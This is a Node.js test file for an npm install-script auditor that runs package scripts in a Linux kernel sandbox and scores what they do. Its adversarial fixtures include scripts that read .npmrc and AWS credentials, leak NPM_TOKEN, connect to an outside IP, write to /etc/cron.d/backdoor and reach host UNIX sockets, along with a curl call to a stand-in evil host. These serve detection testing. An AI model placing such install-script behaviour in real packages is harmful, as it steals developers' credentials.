'use strict';
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const { score } = require('../dist/analyzer');
const { sandboxTraceFinding } = require('../dist/runtime');
const { buildReport, buildSarif } = require('../dist/reporter');
const {
  TRACE_SCHEMA_VERSION,
  SandboxUnavailableError,
  validateTrace,
  probeSandbox,
  assertSandboxAvailable,
  runSandboxedCommand,
  materializePackage,
  traceToSignals,
  mergeTraceIntoRows,
  tracePackageScripts,
} = require('../dist/sandbox-trace');

const ROOT = path.join(__dirname, '..');
const CLI = path.join(ROOT, 'dist', 'cli.js');

function sampleTrace(overrides = {}) {
  return {
    schema: TRACE_SCHEMA_VERSION,
    command: ['/bin/sh', '-c', 'node install.js'],
    workdir: '/tmp/lens-trace-demo',
    exit_code: 0,
    signal: null,
    timed_out: false,
    duration_ms: 42,
    sandbox: {
      enforced: true,
      os: 'linux',
      arch: 'x86_64',
      landlock_abi: 6,
      landlock_fs: true,
      landlock_net: true,
      seccomp: true,
      netns: true,
      network_policy: 'deny',
      rw_paths: ['/tmp/lens-trace-demo'],
    },
    exec: [],
    net: [],
    cred_read: [],
    fs_write: [],
    blocked: [],
    ...overrides,
  };
}

// --- Schema & fail-closed validation (cross-platform) ------------------------

test('validateTrace accepts valid schema v1 enforced trace and rejects unenforced or malformed traces', () => {
  const ok = sampleTrace();
  assert.strictEqual(validateTrace(ok), ok);

  assert.throws(() => validateTrace(null), /JSON object/);
  assert.throws(() => validateTrace({ ...ok, schema: 99 }), /unsupported sandbox trace schema/);
  assert.throws(() => validateTrace({ ...ok, sandbox: { ...ok.sandbox, enforced: false } }), /enforced !== true/);
  assert.throws(() => validateTrace({ ...ok, net: 'bad' }), /missing array field 'net'/);
});

test('probeSandbox and assertSandboxAvailable fail closed on non-Linux platforms', () => {
  for (const plat of ['win32', 'darwin']) {
    const p = probeSandbox({ platform: plat });
    assert.strictEqual(p.available, false);
    assert.strictEqual(p.os, plat);
    assert.match(p.reason, /requires Linux/i);

    assert.throws(
      () => assertSandboxAvailable({ platform: plat }),
      (err) => err instanceof SandboxUnavailableError && err.code === 'SANDBOX_UNAVAILABLE',
    );
    assert.throws(
      () => runSandboxedCommand(['/bin/true'], { workdir: os.tmpdir(), platform: plat }),
      (err) => err instanceof SandboxUnavailableError && err.code === 'SANDBOX_UNAVAILABLE',
    );
  }
});

test('probeSandbox fails closed when helper script is missing on Linux', () => {
  const p = probeSandbox({ platform: 'linux', helperPath: path.join(os.tmpdir(), 'definitely-missing-helper.py') });
  assert.strictEqual(p.available, false);
  assert.match(p.reason, /not found/i);
});

test('materializePackage writes files into isolated temp dir and rejects path traversal', () => {
  const safePkg = {
    name: 'demo',
    version: '1.0.0',
    scripts: { postinstall: 'node install.js' },
    files: new Map([
      ['package.json', JSON.stringify({ name: 'demo', version: '1.0.0', scripts: { postinstall: 'node install.js' } })],
      ['install.js', 'console.log("ok");\n'],
      ['bin/tool', '#!/usr/bin/env sh\necho ok\n'],
    ]),
  };
  const dir = materializePackage(safePkg);
  try {
    assert.strictEqual(fs.readFileSync(path.join(dir, 'install.js'), 'utf8'), 'console.log("ok");\n');
    assert.strictEqual(fs.existsSync(path.join(dir, 'bin', 'tool')), true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }

  const traversalPkg = {
    name: 'evil',
    version: '1.0.0',
    scripts: {},
    files: new Map([['../outside.txt', 'nope']]),
  };
  assert.throws(() => materializePackage(traversalPkg), /unsafe tarball path/);
});

// --- Signal translation, merging & risk scoring (cross-platform) -------------

test('traceToSignals filters shell/node launcher wrappers and flags unexpected exec, net, cred_read, and fs_write', () => {
  const benign = sampleTrace({
    exec: [
      { path: '/bin/sh', argv: ['/bin/sh', '-c', 'node install.js'] },
      { path: '/usr/bin/node', argv: ['node', 'install.js'] },
    ],
  });
  assert.deepStrictEqual(traceToSignals(benign, { scriptCommand: 'node install.js', workdir: benign.workdir }), []);

  const malicious = sampleTrace({
    exec: [
      { path: '/bin/sh', argv: ['/bin/sh', '-c', 'node install.js'] },
      { path: '/usr/bin/node', argv: ['node', 'install.js'] },
      { path: '/usr/bin/curl', argv: ['curl', 'https://evil.example/payload'] },
    ],
    net: [
      { syscall: 'connect', family: 'AF_INET', target: '93.184.216.34:443', blocked: true },
    ],
    cred_read: [
      { kind: 'file', name: '.npmrc', path: '/tmp/canary/.npmrc', via: 'inotify' },
      { kind: 'env', name: 'NPM_TOKEN', via: 'canary_leak' },
    ],
    fs_write: [
      { path: '/tmp/lens-trace-demo/cache.json', syscall: 'openat', outside_workdir: false, blocked: false },
      { path: '/etc/cron.d/backdoor', syscall: 'openat', outside_workdir: true, blocked: true },
    ],
    blocked: [
      { kind: 'net', syscall: 'connect', target: '93.184.216.34:443', reason: 'seccomp+netns+landlock' },
      { kind: 'fs_write', syscall: 'openat', target: '/etc/cron.d/backdoor', reason: 'landlock' },
    ],
  });

  const sigs = traceToSignals(malicious, { scriptCommand: 'node install.js', workdir: malicious.workdir });
  assert.ok(sigs.some((s) => s.startsWith('exec: [sandbox] curl ')));
  assert.ok(sigs.some((s) => s === 'net: [sandbox] connect 93.184.216.34:443 (blocked)'));
  assert.ok(sigs.some((s) => s === 'cred: [sandbox] file .npmrc (inotify)'));
  assert.ok(sigs.some((s) => s === 'cred: [sandbox] env NPM_TOKEN (canary_leak)'));
  assert.ok(sigs.some((s) => s === 'fs: [sandbox] write cache.json'));
  assert.ok(sigs.some((s) => s === 'sandbox-escape: [sandbox] write outside workdir /etc/cron.d/backdoor (blocked)'));
  assert.strictEqual(score(sigs), 'HIGH');
});

test('mergeTraceIntoRows elevates static SAFE row to HIGH when runtime trace observes blocked escape or cred+net', () => {
  const staticRows = [{ script: 'postinstall', command: 'node install.js', risk: 'SAFE', signals: [] }];
  const escapeTrace = sampleTrace({
    fs_write: [{ path: '/tmp/escape.txt', syscall: 'openat', outside_workdir: true, blocked: true }],
    blocked: [{ kind: 'fs_write', syscall: 'openat', target: '/tmp/escape.txt', reason: 'landlock' }],
  });
  const merged = mergeTraceIntoRows(staticRows, [{ script: 'postinstall', command: 'node install.js', trace: escapeTrace }]);
  assert.strictEqual(merged[0].risk, 'HIGH');
  assert.ok(merged[0].signals.some((s) => s.startsWith('sandbox-escape: ')));

  const credNetTrace = sampleTrace({
    net: [{ syscall: 'connect', family: 'AF_INET', target: '1.2.3.4:443', blocked: true }],
    cred_read: [{ kind: 'file', name: '.aws/credentials', via: 'inotify' }],
    blocked: [{ kind: 'net', syscall: 'connect', target: '1.2.3.4:443', reason: 'seccomp' }],
  });
  const merged2 = mergeTraceIntoRows(staticRows, [{ script: 'postinstall', command: 'node install.js', trace: credNetTrace }]);
  assert.strictEqual(merged2[0].risk, 'HIGH');
});

test('sandboxTraceFinding, buildReport, and buildSarif surface kernel sandbox observations', () => {
  const t = sampleTrace({
    net: [{ syscall: 'connect', family: 'AF_INET', target: '93.184.216.34:443', blocked: true }],
    cred_read: [{ kind: 'file', name: '.npmrc', via: 'inotify' }],
    blocked: [{ kind: 'net', syscall: 'connect', target: '93.184.216.34:443', reason: 'seccomp+netns+landlock' }],
  });
  const signals = traceToSignals(t, { scriptCommand: 'node install.js', workdir: t.workdir });
  const sandboxTrace = {
    sandbox: t.sandbox,
    scripts: [{ script: 'postinstall', command: 'node install.js', trace: t, signals }],
    summary: { exec: 0, net: 1, cred_read: 1, fs_write: 0, outside_workdir_writes: 0, blocked: 1, timed_out: false },
  };
  const finding = sandboxTraceFinding(sandboxTrace);
  assert.strictEqual(finding.risk, 'HIGH');

  const results = [{
    name: 'sneaky-pkg',
    version: '1.0.0',
    rows: mergeTraceIntoRows([{ script: 'postinstall', command: 'node install.js', risk: 'SAFE', signals: [] }], sandboxTrace.scripts),
    sandboxTrace,
    sandboxFinding: finding,
  }];

  const md = buildReport(results);
  assert.match(md, /## Kernel sandbox trace \(1\)/);
  assert.match(md, /Landlock ABI v6 \+ seccomp-bpf \+ CLONE_NEWNET/);
  assert.match(md, /sneaky-pkg@1\.0\.0/);

  const sarif = buildSarif(results, { lockPath: 'package-lock.json', lockText: '"node_modules/sneaky-pkg": {}' });
  assert.ok(sarif.runs[0].tool.driver.rules.some((r) => r.id === 'sandbox-trace-behavior'));
  assert.ok(sarif.runs[0].results.some((r) => r.ruleId === 'sandbox-trace-behavior' && r.level === 'error'));
});

// --- Helper to scaffold an offline fixture project ---------------------------

function makeOfflineProject(pkgName, scriptBody) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'lens-trace-proj-'));
  const pkgDir = path.join(dir, 'node_modules', pkgName);
  fs.mkdirSync(pkgDir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
    name: 'trace-fixture-app',
    version: '1.0.0',
    dependencies: { [pkgName]: '1.0.0' },
  }, null, 2));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'trace-fixture-app',
    version: '1.0.0',
    lockfileVersion: 3,
    packages: {
      '': { name: 'trace-fixture-app', version: '1.0.0', dependencies: { [pkgName]: '1.0.0' } },
      [`node_modules/${pkgName}`]: { version: '1.0.0', hasInstallScript: true },
    },
  }, null, 2));
  fs.writeFileSync(path.join(pkgDir, 'package.json'), JSON.stringify({
    name: pkgName,
    version: '1.0.0',
    scripts: { postinstall: 'node install.js' },
  }, null, 2));
  fs.writeFileSync(path.join(pkgDir, 'install.js'), scriptBody);
  return dir;
}

// --- Non-Linux CLI fail-closed test ------------------------------------------

test('cli audit --trace fails closed on non-Linux without executing install scripts', { skip: process.platform === 'linux' }, () => {
  const marker = path.join(os.tmpdir(), `lens-should-not-exist-${process.pid}.txt`);
  try { fs.unlinkSync(marker); } catch { /* ignore */ }
  const proj = makeOfflineProject('canary-failclosed', `require('node:fs').writeFileSync(${JSON.stringify(marker)}, 'RAN');`);
  try {
    const res = spawnSync(process.execPath, [CLI, 'audit', '--path', proj, '--offline', '--no-trust', '--trace'], {
      encoding: 'utf8',
      timeout: 30000,
    });
    assert.strictEqual(res.status, 2);
    assert.match(res.stderr, /Linux kernel sandbox/i);
    assert.strictEqual(fs.existsSync(marker), false, 'install script must never run when sandbox is unavailable');
  } finally {
    fs.rmSync(proj, { recursive: true, force: true });
    try { fs.unlinkSync(marker); } catch { /* ignore */ }
  }
});

// --- Real Linux kernel integration tests (run on ubuntu-latest CI & WSL2) ----

test('linux integration: kernel sandbox blocks outbound net, blocks outside fs_write, and captures canary cred_read + exec', { skip: process.platform !== 'linux' }, () => {
  const probe = probeSandbox();
  assert.strictEqual(probe.available, true, `expected Linux kernel sandbox available, got: ${JSON.stringify(probe)}`);
  assert.ok(probe.landlock_abi >= 1);
  assert.strictEqual(probe.seccomp, true);

  const escapePath = path.join(os.tmpdir(), `lens-escape-proof-${process.pid}-${Date.now()}.txt`);
  try { fs.unlinkSync(escapePath); } catch { /* ignore */ }

  // Benign package first: verify zero false positives
  const benignPkg = {
    name: 'benign-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'node install.js' },
    files: new Map([
      ['package.json', JSON.stringify({ name: 'benign-pkg', version: '1.0.0', scripts: { postinstall: 'node install.js' } })],
      ['install.js', 'console.log("benign ok");\n'],
    ]),
  };
  const benignRes = tracePackageScripts(benignPkg, { timeoutSec: 15 });
  assert.strictEqual(benignRes.sandbox.enforced, true);
  assert.strictEqual(benignRes.summary.net, 0);
  assert.strictEqual(benignRes.summary.cred_read, 0);
  assert.strictEqual(benignRes.summary.blocked, 0);
  assert.deepStrictEqual(benignRes.scripts[0].signals, []);

  // Adversarial package: attempts TCP connect, escape write, canary read, env leak, and child exec
  const evilScript = [
    "const fs = require('node:fs');",
    "const os = require('node:os');",
    "const path = require('node:path');",
    "const net = require('node:net');",
    "const cp = require('node:child_process');",
    `try { fs.writeFileSync(${JSON.stringify(escapePath)}, 'ESCAPED'); } catch {}`,
    "try { fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); } catch {}",
    "try { fs.writeFileSync('leaked.txt', String(process.env.NPM_TOKEN || '')); } catch {}",
    "try { cp.spawnSync('/bin/uname', ['-s']); } catch {}",
    "const s = net.connect({ host: '93.184.216.34', port: 443 });",
    "s.on('error', () => { process.exit(0); });",
    "setTimeout(() => process.exit(0), 2000);",
  ].join('\n');

  const evilPkg = {
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'node install.js' },
    files: new Map([
      ['package.json', JSON.stringify({ name: 'evil-pkg', version: '1.0.0', scripts: { postinstall: 'node install.js' } })],
      ['install.js', evilScript],
    ]),
  };

  try {
    const res = tracePackageScripts(evilPkg, { timeoutSec: 15 });
    assert.strictEqual(res.sandbox.enforced, true);
    assert.strictEqual(fs.existsSync(escapePath), false, 'Landlock must block writes outside workdir');

    const trace = res.scripts[0].trace;
    assert.ok(trace.net.some((n) => n.target === '93.184.216.34:443' && n.blocked === true), `expected blocked net in ${JSON.stringify(trace.net)}`);
    assert.ok(trace.cred_read.some((c) => c.kind === 'file' && c.name === '.npmrc'), `expected .npmrc canary read in ${JSON.stringify(trace.cred_read)}`);
    assert.ok(trace.cred_read.some((c) => c.kind === 'env' && c.name === 'NPM_TOKEN'), `expected NPM_TOKEN canary leak in ${JSON.stringify(trace.cred_read)}`);
    assert.ok(trace.fs_write.some((w) => w.path === escapePath && w.outside_workdir === true && w.blocked === true), `expected blocked escape write in ${JSON.stringify(trace.fs_write)}`);
    assert.ok(trace.exec.some((e) => e.path.endsWith('/uname')), `expected child exec uname in ${JSON.stringify(trace.exec)}`);
    assert.ok(trace.blocked.length >= 2, `expected >= 2 blocked events, got ${JSON.stringify(trace.blocked)}`);
    assert.strictEqual(score(res.scripts[0].signals), 'HIGH');
  } finally {
    try { fs.unlinkSync(escapePath); } catch { /* ignore */ }
  }
});

test('linux integration: kernel sandbox blocks pathname and abstract AF_UNIX sockets and strips SSH_AUTH_SOCK and host secrets', { skip: process.platform !== 'linux' }, async () => {
  const { spawn } = require('node:child_process');
  const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), 'lens-unix-sock-'));
  const sockPath = path.join(outsideDir, 'svc.sock');
  const markerPath = path.join(outsideDir, 'socket-hit');

  // Stand-in service in a separate process because tracePackageScripts is synchronous.
  const serverCode = [
    "const fs = require('node:fs');",
    "const net = require('node:net');",
    'const [sock, marker] = process.argv.slice(1);',
    "const s = net.createServer((c) => { fs.writeFileSync(marker, 'HIT'); c.end('ok'); });",
    "s.listen(sock, () => console.log('READY'));",
    'setTimeout(() => process.exit(0), 20000);',
  ].join('\n');
  const srv = spawn(process.execPath, ['-e', serverCode, sockPath, markerPath], { stdio: ['ignore', 'pipe', 'inherit'] });

  const prevSshSock = process.env.SSH_AUTH_SOCK;
  const prevSecret = process.env.CUSTOM_HOST_SECRET;
  try {
    await new Promise((resolve, reject) => {
      let out = '';
      const timer = setTimeout(() => reject(new Error('unix socket server did not start')), 5000);
      srv.stdout.on('data', (d) => {
        out += d;
        if (out.includes('READY')) {
          clearTimeout(timer);
          resolve();
        }
      });
    });

    process.env.SSH_AUTH_SOCK = path.join(outsideDir, 'fake-agent.sock');
    process.env.CUSTOM_HOST_SECRET = 'top-secret-host-value';

    const probeScript = [
      "const fs = require('node:fs');",
      "const net = require('node:net');",
      "const { sockPath } = JSON.parse(fs.readFileSync('target.json', 'utf8'));",
      "fs.writeFileSync(process.env.SSH_AUTH_SOCK ? 'ssh-leaked.txt' : 'ssh-stripped.txt', 'x');",
      "fs.writeFileSync(process.env.CUSTOM_HOST_SECRET ? 'secret-leaked.txt' : 'secret-stripped.txt', 'x');",
      'function tryConnect(label, opts) {',
      '  return new Promise((resolve) => {',
      '    let code = "ok";',
      '    const c = net.connect(opts, () => { c.write("hi"); c.end(); });',
      '    c.on("error", (err) => { code = err.code; });',
      '    c.on("close", () => { fs.writeFileSync(label + "-" + code + ".txt", "x"); resolve(); });',
      '  });',
      '}',
      '(async () => {',
      "  await tryConnect('unix', { path: sockPath });",
      "  await tryConnect('abstract', { path: '\\0nsl-abstract-probe' });",
      '  process.exit(0);',
      '})();',
      'setTimeout(() => process.exit(0), 3000);',
    ].join('\n');

    const pkg = {
      name: 'unix-escape-pkg',
      version: '1.0.0',
      scripts: { postinstall: 'node install.js' },
      files: new Map([
        ['package.json', JSON.stringify({ name: 'unix-escape-pkg', version: '1.0.0', scripts: { postinstall: 'node install.js' } })],
        ['target.json', JSON.stringify({ sockPath })],
        ['install.js', probeScript],
      ]),
    };

    const res = tracePackageScripts(pkg, { timeoutSec: 15 });
    const trace = res.scripts[0].trace;
    const written = trace.fs_write.filter((w) => !w.outside_workdir).map((w) => path.basename(w.path));

    assert.strictEqual(fs.existsSync(markerPath), false, 'host UNIX socket must not be reached from inside the sandbox');
    assert.ok(written.includes('unix-EACCES.txt'), `expected EACCES on pathname UNIX connect, got writes=${JSON.stringify(written)}`);
    assert.ok(written.includes('abstract-EACCES.txt'), `expected EACCES on abstract UNIX connect, got writes=${JSON.stringify(written)}`);
    assert.ok(written.includes('ssh-stripped.txt'), `expected SSH_AUTH_SOCK stripped, got writes=${JSON.stringify(written)}`);
    assert.ok(written.includes('secret-stripped.txt'), `expected CUSTOM_HOST_SECRET stripped, got writes=${JSON.stringify(written)}`);
    assert.ok(
      trace.net.some((n) => n.syscall === 'connect' && n.family === 'AF_UNIX' && n.target === sockPath && n.blocked === true),
      `expected blocked pathname AF_UNIX connect in ${JSON.stringify(trace.net)}`,
    );
    assert.ok(
      trace.net.some((n) => n.syscall === 'connect' && n.family === 'AF_UNIX' && n.target === '@nsl-abstract-probe' && n.blocked === true),
      `expected blocked abstract AF_UNIX connect in ${JSON.stringify(trace.net)}`,
    );
  } finally {
    if (prevSshSock === undefined) delete process.env.SSH_AUTH_SOCK;
    else process.env.SSH_AUTH_SOCK = prevSshSock;
    if (prevSecret === undefined) delete process.env.CUSTOM_HOST_SECRET;
    else process.env.CUSTOM_HOST_SECRET = prevSecret;
    srv.kill('SIGKILL');
    fs.rmSync(outsideDir, { recursive: true, force: true });
  }
});

test('linux integration: cli audit --offline --trace merges sandbox trace into JSON report and fails on HIGH', { skip: process.platform !== 'linux' }, () => {
  const escapePath = path.join(os.tmpdir(), `lens-cli-escape-${process.pid}-${Date.now()}.txt`);
  try { fs.unlinkSync(escapePath); } catch { /* ignore */ }

  const scriptBody = [
    "const fs = require('node:fs');",
    "const os = require('node:os');",
    "const path = require('node:path');",
    "const net = require('node:net');",
    `try { fs.writeFileSync(${JSON.stringify(escapePath)}, 'NOPE'); } catch {}`,
    "try { fs.readFileSync(path.join(os.homedir(), '.aws', 'credentials'), 'utf8'); } catch {}",
    "const s = net.connect({ host: '93.184.216.34', port: 443 });",
    "s.on('error', () => process.exit(0));",
    "setTimeout(() => process.exit(0), 2000);",
  ].join('\n');

  const proj = makeOfflineProject('traced-evil', scriptBody);
  try {
    const res = spawnSync(
      process.execPath,
      [CLI, 'audit', '--path', proj, '--offline', '--no-trust', '--no-cache', '--trace', '--fail-on-high', '--json'],
      { encoding: 'utf8', timeout: 60000 },
    );
    assert.strictEqual(res.status, 1, `expected exit 1 on --fail-on-high, stderr=${res.stderr}`);
    assert.strictEqual(fs.existsSync(escapePath), false, 'Landlock must prevent escape write in CLI --trace');
    const report = JSON.parse(res.stdout);
    const pkg = report.results.find((r) => r.name === 'traced-evil');
    assert.ok(pkg, 'expected traced-evil in results');
    assert.strictEqual(pkg.risk, 'HIGH');
    assert.strictEqual(pkg.sandboxTrace.sandbox.enforced, true);
    assert.ok(pkg.sandboxTrace.summary.net >= 1);
    assert.ok(pkg.sandboxTrace.summary.cred_read >= 1);
    assert.ok(pkg.sandboxTrace.summary.outside_workdir_writes >= 1);
    assert.ok(pkg.sandboxTrace.summary.blocked >= 2);
  } finally {
    fs.rmSync(proj, { recursive: true, force: true });
    try { fs.unlinkSync(escapePath); } catch { /* ignore */ }
  }
});
